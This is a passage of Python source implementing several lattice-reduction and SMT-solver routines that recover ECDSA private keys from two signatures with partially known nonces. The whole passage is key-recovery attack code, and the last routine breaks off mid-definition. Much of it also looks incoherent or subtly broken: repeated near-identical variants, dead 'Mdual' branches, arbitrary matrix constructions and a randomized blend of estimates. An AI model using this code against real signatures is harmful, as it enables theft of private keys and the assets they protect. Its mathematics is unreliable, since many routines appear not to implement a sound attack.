        known_bits = 256 - unknown_bits
        base_bound = int((N ** 0.5) / (2 ** (known_bits / 2)))
        base_bound = max(1, base_bound)
        if mask & 1:
            shift_inv = MathUtils.inverse_mod(2 ** (256 - unknown_bits), N)
            delta_u = (delta_u * shift_inv) % N; delta_t = (delta_t * shift_inv) % N
        elif mask >> (256 - unknown_bits) == (1 << unknown_bits) - 1:
            delta_u = delta_u >> (256 - unknown_bits); delta_t = delta_t >> (256 - unknown_bits)
        A = delta_u; B = (known_k_val - delta_t) % N
        if A == 0: return None
        dim = 3
        for extra_bits in [0, 8, 16, 24, 32]:
            adjusted_base = base_bound << extra_bits
            bound = self.compute_best_bound(adjusted_base, A, B, N, dim)
            if delta_u.bit_length() < 128:
                M = IntegerMatrix(2,2); M[0,0]=int(N); M[0,1]=0; M[1,0]=int(A); M[1,1]=int(bound)
            elif delta_u.bit_length() < 200:
                M = IntegerMatrix(3,3); M[0,0]=int(N); M[0,1]=0; M[0,2]=0; M[1,0]=int(A); M[1,1]=int(bound); M[1,2]=0; M[2,0]=int(B); M[2,1]=0; M[2,2]=1
            else:
                M = IntegerMatrix(4,4); M[0,0]=int(N); M[0,1]=0; M[0,2]=0; M[0,3]=0; M[1,0]=int(A); M[1,1]=int(bound); M[1,2]=0; M[1,3]=0; M[2,0]=int(B); M[2,1]=0; M[2,2]=1; M[2,3]=0; M[3,0]=int((A*B)%N); M[3,1]=0; M[3,2]=0; M[3,3]=1
            G = GSO.Mat(M); G.update_gso(); LLL.reduction(M)
            for i in range(M.nrows):
                e = int(M[i, -1] if M.ncols > 2 else M[i, 1])
                if abs(e) > bound: continue
                try:
                    d_cand = ((B - e) * MathUtils.inverse_mod(A, N)) % N
                    if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
                except Exception:
                    continue
        return None

    def solve_two_signatures_hybrid_manual(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        inv1 = MathUtils.inverse_mod(s1.s, N); inv2 = MathUtils.inverse_mod(s2.s, N)
        u1 = (s1.r * inv1) % N; u2 = (s2.r * inv2) % N
        t1 = (s1.z * inv1) % N; t2 = (s2.z * inv2) % N
        delta_u = (u1 - u2) % N; delta_t = (t1 - t2) % N
        unknown_bits = 256 - bin(mask).count("1")
        known_bits = 256 - unknown_bits
        base_bound = int((N ** 0.5) / (2 ** (known_bits / 2)))
        base_bound = max(1, base_bound)
        if mask & 1:
            shift_inv = MathUtils.inverse_mod(2 ** (256 - unknown_bits), N)
            delta_u = (delta_u * shift_inv) % N; delta_t = (delta_t * shift_inv) % N
        elif mask >> (256 - unknown_bits) == (1 << unknown_bits) - 1:
            delta_u = delta_u >> (256 - unknown_bits); delta_t = delta_t >> (256 - unknown_bits)
        A = delta_u; B = (known_k_val - delta_t) % N
        if A == 0: return None
        for extra_bits in [0, 8, 16, 24, 32]:
            bound = self.compute_best_bound(base_bound << extra_bits, A, B, N, 3)
            # 2x2
            try:
                M = IntegerMatrix(2,2); M[0,0]=int(N); M[0,1]=0; M[1,0]=int(A); M[1,1]=int(bound)
                G = GSO.Mat(M); G.update_gso(); LLL.reduction(M)
                for i in range(2):
                    e = int(M[i,1])
                    if abs(e) > bound: continue
                    d_cand = ((B - e) * MathUtils.inverse_mod(A, N)) % N
                    if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None): return d_cand
            except Exception: pass
            # 3x3
            try:
                M = IntegerMatrix(3,3); M[0,0]=int(N); M[0,1]=0; M[0,2]=0; M[1,0]=int(A); M[1,1]=int(bound); M[1,2]=0; M[2,0]=int(B); M[2,1]=0; M[2,2]=1
                G = GSO.Mat(M); G.update_gso(); LLL.reduction(M)
                for i in range(3):
                    e = int(M[i,-1])
                    if abs(e) > bound: continue
                    d_cand = ((B - e) * MathUtils.inverse_mod(A, N)) % N
                    if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None): return d_cand
            except Exception: pass
            # 4x4
            try:
                M = IntegerMatrix(4,4); M[0,0]=int(N); M[0,1]=0; M[0,2]=0; M[0,3]=0; M[1,0]=int(A); M[1,1]=int(bound); M[1,2]=0; M[1,3]=0; M[2,0]=int(B); M[2,1]=0; M[2,2]=1; M[2,3]=0; M[3,0]=int((A*B)%N); M[3,1]=0; M[3,2]=0; M[3,3]=1
                G = GSO.Mat(M); G.update_gso(); LLL.reduction(M)
                for i in range(4):
                    e = int(M[i,-1])
                    if abs(e) > bound: continue
                    d_cand = ((B - e) * MathUtils.inverse_mod(A, N)) % N
                    if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None): return d_cand
            except Exception: pass
            for dim in range(5, 11):
                try:
                    M = IntegerMatrix(dim, dim)
                    M[0,0] = int(N)
                    for j in range(1, dim): M[0,j] = 0
                    M[1,0] = int(A); M[1,1] = int(bound)
                    for j in range(2, dim): M[1,j] = 0
                    M[2,0] = int(B); M[2,1] = 0; M[2,2] = 1
                    for j in range(3, dim): M[2,j] = 0
                    for i in range(3, dim):
                        for j in range(dim): M[i,j] = 0
                        M[i,i] = int(bound)
                    G = GSO.Mat(M); G.update_gso(); LLL.reduction(M)
                    for i in range(dim):
                        e = int(M[i,-1])
                        if abs(e) > bound: continue
                        d_cand = ((B - e) * MathUtils.inverse_mod(A, N)) % N
                        if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                            return d_cand
                except Exception: pass
        return None

    def solve_two_signatures_5x5_kannan(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count("1")
        bound = (2 ** (unknown_bits // 2)) * 4
        inv_s1 = MathUtils.inverse_mod(s1.s, N); inv_s2 = MathUtils.inverse_mod(s2.s, N)
        alpha1 = (s1.r * inv_s1) % N; beta1 = (s1.z * inv_s1) % N
        alpha2 = (s2.r * inv_s2) % N; beta2 = (s2.z * inv_s2) % N
        B1 = (beta1 - known_k_val) % N; B2 = (beta2 - known_k_val) % N
        M = IntegerMatrix(5,5)
        scale = int(bound * 2)
        M[0,0] = int(N * scale); M[1,1] = int(N * scale)
        M[2,0] = int(alpha1 * scale); M[2,2] = int(bound)
        M[3,1] = int(alpha2 * scale); M[3,2] = int(bound)
        M[4,0] = int(B1 * scale); M[4,1] = int(B2 * scale)
        M[4,2] = 0; M[4,3] = int(bound); M[4,4] = int(bound)
        LLL.reduction(M); BKZ.reduction(M, BKZ.Param(30))
        for i in range(M.nrows):
            val_d_scaled = int(M[i,2])
            if val_d_scaled == 0: continue
            d_cand = val_d_scaled // bound
            for sign in [1, -1]:
                check = (d_cand * sign) % N
                if self.verifier.check_key(check, sig=cluster[0], full_k=None):
                    return check
                for offset in range(1, 100):
                    if self.verifier.check_key((check + offset) % N, sig=cluster[0], full_k=None):
                        return (check + offset) % N
                    if self.verifier.check_key((check - offset) % N, sig=cluster[0], full_k=None):
                        return (check - offset) % N
        return None

    def solve_two_signatures_hybrid_ULTRA(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        r1, s1v, z1 = s1.r, s1.s, s1.z
        r2, s2v, z2 = s2.r, s2.s, s2.z
        A = (s1v - s2v) % N; B = (z1 - z2) % N; C = (r1 - r2) % N
        if C == 0: return None
        bounds = [2**(256 - bin(mask).count('1'))]
        dims = [5,6,7,8,9,10]
        for bound in bounds:
            for dim in dims:
                for embedding_id in range(3):
                    M = IntegerMatrix(dim, dim)
                    M[0,0] = int(N)
                    M[1,0] = int(A); M[1,1] = int(bound)
                    M[2,0] = int(C); M[2,2] = int(bound)
                    M[3,0] = int(B); M[3,3] = 1
                    if dim >= 6:
                        M[4,0] = int(s1v); M[4,4] = int(bound)
                        M[5,0] = int(s2v); M[5,5] = int(bound)
                    if dim >= 8:
                        M[6,0] = int(z1); M[6,6] = int(bound)
                        M[7,0] = int(z2); M[7,7] = int(bound)
                    if dim >= 10:
                        M[8,0] = int(r1); M[8,8] = int(bound)
                        M[9,0] = int(r2); M[9,9] = int(bound)
                    if embedding_id == 1:
                        M[3,3] = int(bound)
                    if embedding_id == 2:
                        M[2,2] = 1
                    for i in range(dim):
                        if M[i,i] == 0: M[i,i] = int(bound)
                    for block in [min(20, dim), min(30, dim), min(40, dim)]:
                        BKZ.reduction(M, BKZ.Param(block_size=block, max_loops=6, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                    rows = list(M)
                    for i in range(len(rows)):
                        for j in range(i, len(rows)):
                            v1 = rows[i]; v2 = rows[j]
                            for vec in [v1, v2, tuple(int(x)+int(y) for x,y in zip(v1, v2)), tuple(int(x)-int(y) for x,y in zip(v1, v2))]:
                                for pos in range(1, min(5, dim)):
                                    e = int(vec[pos])
                                    if abs(e) < bound:
                                        try:
                                            d = ((B - e) * MathUtils.inverse_mod(C, N)) % N
                                            if self.verifier.check_key(d, sig=cluster[0], full_k=None):
                                                return d
                                        except Exception:
                                            pass
        return None

    def solve_two_signatures_MEGA_FOUR(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        r1, s1v, z1 = s1.r, s1.s, s1.z
        r2, s2v, z2 = s2.r, s2.s, s2.z
        inv_s1 = MathUtils.inverse_mod(s1v, N); inv_s2 = MathUtils.inverse_mod(s2v, N)
        alpha1 = (r1 * inv_s1) % N; beta1  = (z1 * inv_s1) % N
        alpha2 = (r2 * inv_s2) % N; beta2  = (z2 * inv_s2) % N
        B1 = (beta1 - known_k_val) % N; B2 = (beta2 - known_k_val) % N
        A = (s1v - s2v) % N; B = (z1 - z2) % N; C = (r1 - r2) % N
        if C == 0: return None
        bounds = [2**(256 - bin(mask).count('1'))]
        dims = [5,6,7,8,9,10]
        for bound in bounds:
            scale = int(bound * 2)
            for dim in dims:
                for embedding_id in range(4):
                    M = IntegerMatrix(dim, dim)
                    M[0,0] = int(N * scale)
                    M[1,0] = int(A * scale); M[1,1] = int(bound)
                    M[2,0] = int(C * scale); M[2,2] = int(bound)
                    M[3,0] = int(B * scale); M[3,3] = 1
                    if dim >= 6:
                        M[4,0] = int(alpha1 * scale); M[4,4] = int(bound)
                        M[5,0] = int(alpha2 * scale); M[5,5] = int(bound)
                    if dim >= 8:
                        M[6,0] = int(beta1 * scale); M[6,6] = int(bound)
                        M[7,0] = int(beta2 * scale); M[7,7] = int(bound)
                    if dim >= 10:
                        M[8,0] = int(B1 * scale); M[8,8] = int(bound)
                        M[9,0] = int(B2 * scale); M[9,9] = int(bound)
                    if dim >= 5:
                        M[0,1] = int(N * scale)
                        M[2,1] = int(alpha1 * scale)
                        M[3,1] = int(alpha2 * scale)
                    if embedding_id == 1:
                        M[3,3] = int(bound)
                    if embedding_id == 2:
                        M[2,2] = 1
                    if embedding_id == 3:
                        M[1,1] = 1
                    for i in range(dim):
                        if M[i,i] == 0: M[i,i] = int(bound)
                    for block in [min(20,dim), min(30,dim), min(40,dim)]:
                        BKZ.reduction(M, BKZ.Param(block_size=block, max_loops=8, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                    rows = list(M)
                    for i in range(len(rows)):
                        for j in range(i, len(rows)):
                            for k in range(j, len(rows)):
                                v1 = rows[i]; v2 = rows[j]; v3 = rows[k]
                                for vec in [v1, v2, v3, 
                                            tuple(int(x)+int(y) for x,y in zip(v1, v2)), 
                                            tuple(int(x)-int(y) for x,y in zip(v1, v2)), 
                                            tuple(int(x)+int(y) for x,y in zip(v1, v3)), 
                                            tuple(int(x)+int(y) for x,y in zip(v2, v3))]:
                                    for pos in range(1, min(6, dim)):
                                        e = int(vec[pos])
                                        if abs(e) < bound:
                                            try:
                                                d = ((B - e) * MathUtils.inverse_mod(C, N)) % N
                                                if self.verifier.check_key(d, sig=cluster[0], full_k=None):
                                                    return d
                                                for off in range(1, 200):
                                                    if self.verifier.check_key((d+off)%N, sig=cluster[0], full_k=None): return (d+off)%N
                                                    if self.verifier.check_key((d-off)%N, sig=cluster[0], full_k=None): return (d-off)%N
                                            except Exception:
                                                pass
        return None

    def solve_two_signatures_MEGA_HYBRID_sns(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        r1, s1v, z1 = s1.r, s1.s, s1.z
        r2, s2v, z2 = s2.r, s2.s, s2.z
        inv_s1 = MathUtils.inverse_mod(s1v, N); inv_s2 = MathUtils.inverse_mod(s2v, N)
        alpha1 = (r1 * inv_s1) % N; beta1  = (z1 * inv_s1) % N
        alpha2 = (r2 * inv_s2) % N; beta2  = (z2 * inv_s2) % N
        B1 = (beta1 - known_k_val) % N; B2 = (beta2 - known_k_val) % N
        A = (s1v - s2v) % N; B = (z1 - z2) % N; C = (r1 - r2) % N
        if C == 0: return None
        bounds = [2**(256 - bin(mask).count('1'))]
        dims = [6,7,8,9,10]
        candidates = set()
        for bound in bounds:
            low = int(bound // 2); high = int(bound * 2); scale = int(high)
            for dim in dims:
                for restart in range(3):
                    M = IntegerMatrix(dim, dim)
                    M[0,0] = int(N * scale)
                    M[1,0] = int(A * scale); M[1,1] = int(high)
                    M[2,0] = int(C * scale); M[2,2] = int(low)
                    M[3,0] = int(B * scale); M[3,3] = 1
                    M[4,0] = int((alpha1 - alpha2) * scale); M[4,4] = int(high)
                    if dim >= 7:
                        M[5,0] = int(alpha1 * scale); M[5,5] = int(high)
                    if dim >= 8:
                        M[6,0] = int(alpha2 * scale); M[6,6] = int(high)
                    if dim >= 9:
                        M[7,0] = int(beta1 * scale); M[7,7] = int(high)
                    if dim >= 10:
                        M[8,0] = int(beta2 * scale); M[8,8] = int(high)
                        M[9,9] = int(high)
                    for i in range(dim):
                        if M[i,i] == 0: M[i,i] = int(high)
                    for block in [min(25,dim), min(35,dim), min(45,dim)]:
                        BKZ.reduction(M, BKZ.Param(block_size=block, max_loops=6, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                    G = GSO.Mat(M); G.update_gso()
                    short_vecs = []
                    for i in range(min(6, dim)):
                        short_vecs.append(M[i])
                    target = [int(B)] + [0]*(dim-1)
                    try:
                        babai = G.babai(target)
                        short_vecs.append(babai)
                    except Exception:
                        pass
                    rows = list(short_vecs)
                    for i in range(len(rows)):
                        for j in range(i, len(rows)):
                            v = tuple(int(a)+int(b) for a,b in zip(rows[i], rows[j]))
                            rows.append(v)
                    for vec in rows:
                        for pos in range(1, min(6, dim)):
                            e = int(vec[pos])
                            if abs(e) < high:
                                try:
                                    d = ((B - e) * MathUtils.inverse_mod(C, N)) % N
                                    candidates.add(d)
                                except Exception:
                                    pass
        for d in candidates:
            if self.verifier.check_key(d, sig=cluster[0], full_k=None):
                return d
            for step in [1,2,4,8,16,32,64,128]:
                if self.verifier.check_key((d+step)%N, sig=cluster[0], full_k=None): return (d+step)%N
                if self.verifier.check_key((d-step)%N, sig=cluster[0], full_k=None): return (d-step)%N
        return None

    def solve_two_signatures_MEGA_HYBRID_ULTRA(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        r1,s1v,z1 = s1.r, s1.s, s1.z
        r2,s2v,z2 = s2.r, s2.s, s2.z
        invs1 = MathUtils.inverse_mod(s1v,N); invs2 = MathUtils.inverse_mod(s2v,N)
        alpha1 = (r1 * invs1) % N; beta1  = (z1 * invs1) % N
        alpha2 = (r2 * invs2) % N; beta2  = (z2 * invs2) % N
        bounds = [2**(256 - bin(mask).count('1'))]
        candidates = set()
        for bound in bounds:
            center = known_k_val; low = int(center - bound); high = int(center + bound); scale = int(bound * 4)
            for restart in range(4):
                dim = 6
                M = IntegerMatrix(dim, dim)
                M[0,0] = int(N * scale)
                M[1,0] = int(alpha1 * scale); M[1,1] = int(high)
                M[2,0] = int(alpha2 * scale); M[2,2] = int(high)
                M[3,0] = int(-1 * scale); M[3,3] = int(high)
                M[4,0] = int(beta1 * scale); M[4,4] = int(bound)
                M[5,0] = int(beta2 * scale); M[5,5] = int(bound)
                for i in range(dim):
                    if M[i,i] == 0: M[i,i] = int(high)
                for block in [20,25,30,35,40,45,50]:
                    block = min(block, dim)
                    BKZ.reduction(M, BKZ.Param(block_size=block, max_loops=4, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                try:
                    Mdual = None
                except Exception:
                    Mdual = None
                G = GSO.Mat(M); G.update_gso()
                short = []
                for i in range(min(6,dim)):
                    short.append(M[i])
                target = [int(beta1)] + [0]*(dim-1)
                try:
                    bab = G.babai(target)
                    short.append(bab)
                except Exception:
                    pass
                for v in short:
                    try:
                        k1 = int(v[1]); k2 = int(v[2]); d  = int(v[3])
                        d1 = ((s1v * k1 - z1) * MathUtils.inverse_mod(r1,N)) % N
                        d2 = ((s2v * k2 - z2) * MathUtils.inverse_mod(r2,N)) % N
                        if d1 == d2:
                            candidates.add(d1)
                    except Exception:
                        pass
                if Mdual:
                    for v in Mdual:
                        try:
                            k1 = int(v[1]); k2 = int(v[2])
                            d1 = ((s1v * k1 - z1) * MathUtils.inverse_mod(r1,N)) % N
                            d2 = ((s2v * k2 - z2) * MathUtils.inverse_mod(r2,N)) % N
                            if d1 == d2:
                                candidates.add(d1)
                        except Exception:
                            pass
        for d in candidates:
            if self.verifier.check_key(d, sig=cluster[0], full_k=None):
                return d
            for step in [1,2,4,8,16,32,64,128,256]:
                if self.verifier.check_key((d+step)%N, sig=cluster[0], full_k=None): return (d+step)%N
                if self.verifier.check_key((d-step)%N, sig=cluster[0], full_k=None): return (d-step)%N
        return None

    def solve_two_signatures_MEGA_HYBRID_ULTRA_suii(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        r1,s1v,z1 = s1.r, s1.s, s1.z
        r2,s2v,z2 = s2.r, s2.s, s2.z
        total_bits = 256
        known_bits = bin(mask).count('1')
        bound = 2**(total_bits - known_bits)
        candidates = set()
        gaps = self.extract_bit_gaps(mask)
        bounds = self.generate_gap_bounds(gaps)
        dims = list(range(5,125)) + [246]
        for bound_val in bounds:
            scale = int(bound_val * 2)
            center = int(known_k_val)
            low = int(center - bound_val)
            high = int(center + bound_val)
            for dim in dims:
                for embedding_id in range(4):
                    M = IntegerMatrix(dim, dim)
                    M[0,0] = int(N * scale)
                    M[1,0] = int(s1v * scale); M[1,3] = int(-r1 * scale); M[1,1] = int(high)
                    M[2,0] = int(s2v * scale); M[2,3] = int(-r2 * scale); M[2,2] = int(high)
                    M[3,1] = int(1 * scale); M[3,2] = int(-1 * scale); M[3,3] = int(high)
                    if embedding_id == 0:
                        M[4,0] = int(low); M[4,4] = int(bound_val)
                    elif embedding_id == 1:
                        M[4,0] = int(high); M[4,4] = int(bound_val)
                    elif embedding_id == 2:
                        M[4,0] = int((low+high)//2); M[4,4] = int(bound_val)
                    else:
                        M[4,0] = int(center); M[4,4] = int(bound_val)
                    for i in range(dim):
                        if M[i,i] == 0:
                            M[i,i] = int(high)
                    for block in [20,25,30,35,40,45,50,60]:
                        block = min(block, dim)
                        BKZ.reduction(M, BKZ.Param(block_size=block, max_loops=4, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                    try:
                        Mdual = None
                    except Exception:
                        Mdual = None
                    G = GSO.Mat(M); G.update_gso()
                    short_vectors = [M[i] for i in range(min(6,dim))]
                    target = [0]*dim
                    try:
                        bab = G.babai(target)
                        short_vectors.append(bab)
                    except Exception:
                        pass
                    def extract_candidates_and_scan(vectors):
                        for v in vectors:
                            try:
                                k1 = int(v[1]); k2 = int(v[2]); d  = int(v[3])
                                d1 = ((s1v * k1 - z1) * MathUtils.inverse_mod(r1,N)) % N
                                d2 = ((s2v * k2 - z2) * MathUtils.inverse_mod(r2,N)) % N
                                if d1 == d2:
                                    for off in range(1, 200):
                                        if self.verifier.check_key((d1+off)%N, sig=cluster[0], full_k=None): 
                                            return (d1+off)%N
                                        if self.verifier.check_key((d1-off)%N, sig=cluster[0], full_k=None): 
                                            return (d1-off)%N
                                    candidates.add(d1)
                            except Exception:
                                continue
                        return None
                    res = extract_candidates_and_scan(short_vectors)
                    if res is not None:
                        return res
                    if Mdual:
                        res = extract_candidates_and_scan(Mdual)
                        if res is not None:
                            return res
        return None

    def solve_two_signatures_MEGA_HYBRID_ULTRA_666(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        r1, s1v, z1 = s1.r, s1.s, s1.z
        r2, s2v, z2 = s2.r, s2.s, s2.z
        total_bits = 256
        known_bits = bin(mask).count('1')
        bound = 2**(total_bits - known_bits)
        final_candidates = set()
        gaps = self.extract_bit_gaps(mask)
        bounds_list = self.generate_gap_bounds(gaps)
        dims = list(range(5,125)) + [246]
        def extract_candidates_and_scan(vectors):
            for v in vectors:
                try:
                    k1 = int(v[1]); k2 = int(v[2]); d  = int(v[3])
                    d1 = ((s1v * k1 - z1) * MathUtils.inverse_mod(r1,N)) % N
                    d2 = ((s2v * k2 - z2) * MathUtils.inverse_mod(r2,N)) % N
                    if d1 == d2:
                        for off in range(1, 200):
                            if self.verifier.check_key((d1+off)%N, sig=cluster[0], full_k=None): 
                                return (d1+off)%N
                            if self.verifier.check_key((d1-off)%N, sig=cluster[0], full_k=None): 
                                return (d1-off)%N
                        final_candidates.add(d1)
                except Exception:
                    continue
            return None
        for bound_val in bounds_list:
            scale = int(bound_val * 2)
            center = int(known_k_val)
            low = int(center - bound_val)
            high = int(center + bound_val)
            for dim in dims:
                for embedding_id in range(4):
                    M = IntegerMatrix(dim, dim)
                    M[0,0] = int(N*scale)
                    M[1,0] = int(s1v*scale); M[1,3] = int(-r1*scale); M[1,1] = int(high)
                    M[2,0] = int(s2v*scale); M[2,3] = int(-r2*scale); M[2,2] = int(high)
                    M[3,1] = int(1*scale); M[3,2] = int(-1*scale); M[3,3] = int(high)
                    if embedding_id == 0:
                        M[4,0] = int(low); M[4,4] = int(bound_val)
                    elif embedding_id == 1:
                        M[4,0] = int(high); M[4,4] = int(bound_val)
                    elif embedding_id == 2:
                        M[4,0] = int((low+high)//2); M[4,4] = int(bound_val)
                    else:
                        M[4,0] = int(center); M[4,4] = int(bound_val)
                    for i in range(dim):
                        if M[i,i] == 0: M[i,i] = int(high)
                    for block in [20,25,30,35,40,45,50,60]:
                        blk = min(block, dim)
                        BKZ.reduction(M, BKZ.Param(block_size=blk, max_loops=4, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                    try:
                        Mdual = None
                    except Exception:
                        Mdual = None
                    G = GSO.Mat(M); G.update_gso()
                    try:
                        Babai = M.LLL()
                        short_vectors = [Babai.row(i) for i in range(min(dim,6))]
                    except Exception:
                        short_vectors = []
                    k1 = BitVec('k1', 512); k2 = BitVec('k2', 512); d  = BitVec('d', 512)
                    solver = Solver()
                    solver.add((s1v * k1 - r1 * d - z1) % N == 0)
                    solver.add((s2v * k2 - r2 * d - z2) % N == 0)
                    solver.add((k1 & mask) == known_k_val)
                    solver.add((k2 & mask) == known_k_val)
                    solver.add(d > 0, d < N); solver.add(k1 > 0, k1 < N)
                    for v in short_vectors:
                        solver.add(k1 >= abs(int(v[0])), k1 <= abs(int(v[0]))+bound_val//8)
                        solver.add(k2 >= abs(int(v[1])), k2 <= abs(int(v[1]))+bound_val//8)
                    if solver.check() == sat:
                        model = solver.model()
                        candidate_vector = [(0, model[k1].as_long(), model[k2].as_long(), model[d].as_long())]
                        res = extract_candidates_and_scan(candidate_vector)
                        if res is not None:
                            return res
                    if Mdual:
                        dual_vectors = [Mdual.row(i) for i in range(min(dim,6))]
                        res = extract_candidates_and_scan(dual_vectors)
                        if res is not None:
                            return res
        return None

    def solve_two_signatures_MEGA_HYBRID_ULTRA_opip(self, cluster, mask, known_k_val):
        def low_s_normalize(s, N_val): return s if s <= N_val//2 else N_val - s
        def safe_inverse(s, N_val):
            inv = pow(s, -1, N_val)
            if (s * inv) % N_val != 1: raise ValueError("Bad modular inverse")
            return inv
        def fixed256(x): return x & FULL_MASK
        def centered(x, N_val):
            x %= N_val
            return x - N_val if x > N_val//2 else x
        def det_mod(x, N_val): return x % N_val
        def best_sign_match(k, mask, known):
            k1 = fixed256(k); k2 = fixed256(-k)
            c1 = bin((k1 & mask) ^ known).count("1"); c2 = bin((k2 & mask) ^ known).count("1")
            return k1 if c1 <= c2 else k2
        segments = self.extract_bit_gaps(mask)
        total_known_bits = sum(seg["length"] for seg in segments)
        def gap_soft_match(k, known, segments, threshold=0.9):
            score = 0
            for seg in segments:
                pos = seg["shift"]; length = seg["length"]
                seg_mask = ((1 << length) - 1) << pos
                kb = (k & seg_mask) >> pos; nb = (known & seg_mask) >> pos
                same = length - bin(kb ^ nb).count("1")
                score += same
            return score >= int(threshold * total_known_bits)
        s1, s2 = cluster
        r1, s1v, z1 = s1.r, s1.s, s1.z
        r2, s2v, z2 = s2.r, s2.s, s2.z
        mask = fixed256(mask)
        if mask == 0: return None
        s1v = low_s_normalize(s1v, N); s2v = low_s_normalize(s2v, N)
        inv_s1 = safe_inverse(s1v, N); inv_s2 = safe_inverse(s2v, N)
        u1 = det_mod(z1 * inv_s1, N); t1 = det_mod(r1 * inv_s1, N)
        u2 = det_mod(z2 * inv_s2, N); t2 = det_mod(r2 * inv_s2, N)
        u1 = centered(u1, N); t1 = centered(t1, N); u2 = centered(u2, N); t2 = centered(t2, N)
        known_k_val = fixed256(known_k_val)
        total_bits = 256; known_bits = bin(mask).count("1")
        bound = 2 ** (total_bits - known_bits)
        bounds_list = self.generate_gap_bounds(segments)
        dims = list(range(5,125)) + [246]
        def extract_candidates_and_scan(vectors):
            for v in vectors:
                try:
                    d = det_mod(int(v[3]), N)
                    k1 = det_mod(u1 + t1*d, N); k2 = det_mod(u2 + t2*d, N)
                    k1 = fixed256(centered(k1, N)); k2 = fixed256(centered(k2, N))
                    k1 = best_sign_match(k1, mask, known_k_val)
                    k2 = best_sign_match(k2, mask, known_k_val)
                    if gap_soft_match(k1, known_k_val, segments) and gap_soft_match(k2, known_k_val, segments):
                        for off in range(1, 500):
                            cand = det_mod(d + off, N)
                            if self.verifier.check_key(cand, sig=cluster[0], full_k=None):
                                return cand
                            cand = det_mod(d - off, N)
                            if self.verifier.check_key(cand, sig=cluster[0], full_k=None):
                                return cand
                except Exception:
                    continue
            return None
        for bound_val in bounds_list:
            scale = int(bound_val * 2); center = int(known_k_val)
            low = int(center - bound_val); high = int(center + bound_val)
            for dim in dims:
                for embedding_id in range(4):
                    M = IntegerMatrix(dim, dim)
                    M[0,0] = int(N * scale)
                    M[1,0] = int(t1 * scale); M[1,3] = int(-1 * scale); M[1,1] = int(high)
                    M[2,0] = int(t2 * scale); M[2,3] = int(-1 * scale); M[2,2] = int(high)
                    M[3,0] = int((u1 - u2) * scale); M[3,3] = int(high)
                    if embedding_id == 0:
                        M[4,0] = int(low); M[4,4] = int(bound_val)
                    elif embedding_id == 1:
                        M[4,0] = int(high); M[4,4] = int(bound_val)
                    elif embedding_id == 2:
                        M[4,0] = int((low + high)//2); M[4,4] = int(bound_val)
                    else:
                        M[4,0] = int(center); M[4,4] = int(bound_val)
                    for i in range(dim):
                        if M[i,i] == 0:
                            M[i,i] = int(high)
                    for block in [25,30,35,40,45,50,60]:
                        blk = min(block, dim)
                        BKZ.reduction(M, BKZ.Param(block_size=blk, max_loops=3))
                    try:
                        Mdual = None
                    except Exception:
                        Mdual = None
                    try:
                        Babai = M.LLL()
                        short_vectors = [Babai.row(i) for i in range(min(dim,6))]
                    except Exception:
                        short_vectors = []
                    d = BitVec('d', 512)
                    solver = Solver()
                    solver.add(((u1 + t1*d) ^ known_k_val) & mask == 0)
                    solver.add(((u2 + t2*d) ^ known_k_val) & mask == 0)
                    solver.add(d > 0, d < N)
                    for v in short_vectors:
                        solver.add(d >= abs(int(v[3])), d <= abs(int(v[3])) + bound_val//8)
                    if solver.check() == sat:
                        model = solver.model()
                        d_val = model[d].as_long()
                        for off in range(500):
                            cand = det_mod(d_val + off, N)
                            if self.verifier.check_key(cand, sig=cluster[0], full_k=None):
                                return cand
                            cand = det_mod(d_val - off, N)
                            if self.verifier.check_key(cand, sig=cluster[0], full_k=None):
                                return cand
                    if Mdual:
                        dual_vectors = [Mdual.row(i) for i in range(min(dim,6))]
                        res = extract_candidates_and_scan(dual_vectors)
                        if res:
                            return res
        return None

    def solve_two_signatures_OMEGA_SIGNATURE_APOCALYPSE(self, cluster, mask, known_k_val):
        def gsa_delta(beta): return (beta/(2*math.pi*math.e))**(1/(2*beta))
        def ut_delta(beta): return (beta/(2*math.pi*math.e))**(1/(2*(beta-1)))
        def cn11_delta(beta):
            beta = float(max(beta,2))
            return ((beta/(2*math.pi*math.e))**(1/(2*(beta-1)))) * ((math.pi*beta)**(1/(2*beta)))
        def dm_delta(beta): return cn11_delta(beta) * (1 + 1.0/(beta+1))
        def dual_hkz_delta(beta):
            d0 = cn11_delta(beta)
            return d0 ** (beta/(beta-1))
        def randomized_delta(beta):
            mu = cn11_delta(beta)
            sigma = mu * (0.02 + 0.25/beta)
            return random.gauss(mu, sigma)
        def sieve_delta(beta):
            c = 0.32
            return ((beta/(2*math.pi*math.e))**(1/(2*beta))) * (2**(c/beta))
        def lattice_skew_factor(dim, bound):
            r = math.log(bound+2)/max(dim,1)
            if r > 3:
                return 1.25
            elif r > 2:
                return 1.15
            return 1.0
        def fused_delta(beta, dim, bound):
            skew = lattice_skew_factor(dim, bound)
            vals = [0.05 * gsa_delta(beta), 0.10 * ut_delta(beta), 0.25 * cn11_delta(beta), 0.15 * dm_delta(beta), 0.20 * dual_hkz_delta(beta) * skew, 0.15 * randomized_delta(beta), 0.10 * sieve_delta(beta)]
            return sum(vals) / sum([0.05,0.10,0.25,0.15,0.20*skew,0.15,0.10])
        def fused_expected_norm(beta, dim, detL, bound):
            delta = fused_delta(beta, dim, bound)
            return (delta ** (dim-1)) * (detL ** (1.0/dim))
        def fused_scale(bound_val, dim, beta):
            detL = N * (bound_val ** (dim-1))
            pred = fused_expected_norm(beta, dim, detL, bound_val)
            return int(max(1, pred / max(bound_val,1)))
